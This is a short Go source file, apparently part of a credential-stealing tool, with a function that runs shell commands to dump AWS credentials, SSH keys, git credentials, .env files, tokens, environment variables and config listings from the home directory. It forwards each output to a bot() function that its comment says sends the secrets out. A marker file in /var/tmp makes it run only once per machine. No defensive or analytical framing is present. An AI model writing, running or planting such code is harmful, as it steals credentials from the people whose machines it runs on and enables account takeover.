
package main



//get secrets


import (

"os"
"os/exec"
"fmt"

)

func secret(){


fmt.Println("verify  secre ..")



//verify file in var tmp no send 2 vez the secrets na mesma maquina
     

_, err_op := os.Open("/var/tmp/atila_secret_ok")
 

if err_op == nil { fmt.Println("secret send ok return  ..") ;  return  }


path := [] string{


"echo aws::cred ; cat  $HOME/.aws/credentials ; echo aws::cred ",
"cat  $HOME/.env",
"echo ssh::key  ; ifconfig ; hostname -i ;  cat  $HOME/.ssh/* ; echo ssh::key",
"echo git::cred ; cat  $HOME/.git-credentials ; echo git::cred ",
"cat  $HOME/*yml ;  cat $HOME/*yaml ;   cat $HOME/*md ; cat $HOME/token" ,
"printenv",
//"cat $HOME/.bash_history | head -n 100", 
"cat $HOME/.token ;cat  $HOME/credentials",
"echo ::$HOME::config  ; ls  $HOME/.config ; echo ::HOME::config",

"echo ok  > /var/tmp/atila_secret_ok", //sinaliza que os secrets ja forom coletados
  
}



for p := 0 ; p < len(path); p++{

//fmt.Println(path[p])

sec := exec.Command("sh" , "-c" , path[p])
 
out , err_co := sec.CombinedOutput()
 
if err_co != nil { continue  }

sec_str := string(out)


bot(sec_str) //send secret by boot

}






}




//func main(){secret()}
  
